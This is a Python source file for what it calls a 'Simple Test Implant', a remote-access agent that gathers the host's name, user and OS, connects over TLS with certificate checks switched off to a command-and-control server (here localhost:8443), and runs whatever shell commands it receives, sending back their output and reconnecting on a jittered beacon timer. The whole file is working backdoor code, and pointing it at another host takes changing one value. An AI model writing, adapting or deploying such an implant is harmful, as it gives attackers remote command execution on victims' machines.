import socket
import ssl
import json
import time
import random
import platform
import subprocess
import os

print("🚀 Starting Simple Test Implant...")

class SimpleImplant:
    def __init__(self):
        self.c2_host = 'localhost'
        self.c2_port = 8443
        self.agent_id = self.generate_id()
        self.beacon_interval = 10
        
    def generate_id(self):
        hostname = platform.node()
        username = os.getenv('USERNAME', 'unknown')
        return f"{hostname}-{username}-{random.randint(1000,9999)}"
    
    def collect_system_info(self):
        return {
            'agent_id': self.agent_id,
            'hostname': platform.node(),
            'os': platform.system(),
            'username': os.getenv('USERNAME', 'unknown'),
            'timestamp': time.time()
        }
    
    def execute_command(self, command_data):
        try:
            cmd = command_data.get('cmd', '')
            print(f"[+] Executing: {cmd}")
            
            result = subprocess.run(
                cmd, 
                shell=True, 
                capture_output=True, 
                text=True,
                timeout=10
            )
            
            return {
                'success': True,
                'output': result.stdout.strip(),
                'error': result.stderr.strip()
            }
        except Exception as e:
            return {'success': False, 'error': str(e)}
    
    def connect_to_c2(self):
        try:
            context = ssl.create_default_context()
            context.check_hostname = False
            context.verify_mode = ssl.CERT_NONE
            
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            ssl_sock = context.wrap_socket(sock, server_hostname=self.c2_host)
            ssl_sock.settimeout(10)
            ssl_sock.connect((self.c2_host, self.c2_port))
            
            return ssl_sock
        except Exception as e:
            print(f"[-] Connection failed: {e}")
            return None
    
    def beacon(self):
        beacon_count = 0
        while True:
            try:
                beacon_count += 1
                print(f"[+] Beacon attempt {beacon_count}...")
                
                sock = self.connect_to_c2()
                if not sock:
                    raise ConnectionError("Failed to connect to C2")
                
                # Send handshake
                system_info = self.collect_system_info()
                sock.send(json.dumps(system_info).encode())
                print(f"[+] Connected! Agent ID: {self.agent_id}")
                
                # Command loop
                while True:
                    data = sock.recv(4096)
                    if not data:
                        break
                    
                    command = json.loads(data.decode())
                    print(f"[+] Received command: {command}")
                    
                    result = self.execute_command(command)
                    print(f"[+] Command result: {result}")
                    
                    sock.send(json.dumps(result).encode())
                    print("[+] Result sent to C2")
                
                sock.close()
                print("[-] Connection closed")
                
            except socket.timeout:
                print("[-] Socket timeout")
            except Exception as e:
                print(f"[-] Error: {e}")
            
            # Wait before reconnecting
            sleep_time = self.beacon_interval * (1 + random.uniform(-0.2, 0.2))
            print(f"[+] Sleeping for {sleep_time:.2f} seconds...")
            time.sleep(sleep_time)

if __name__ == "__main__":
    implant = SimpleImplant()
    implant.beacon()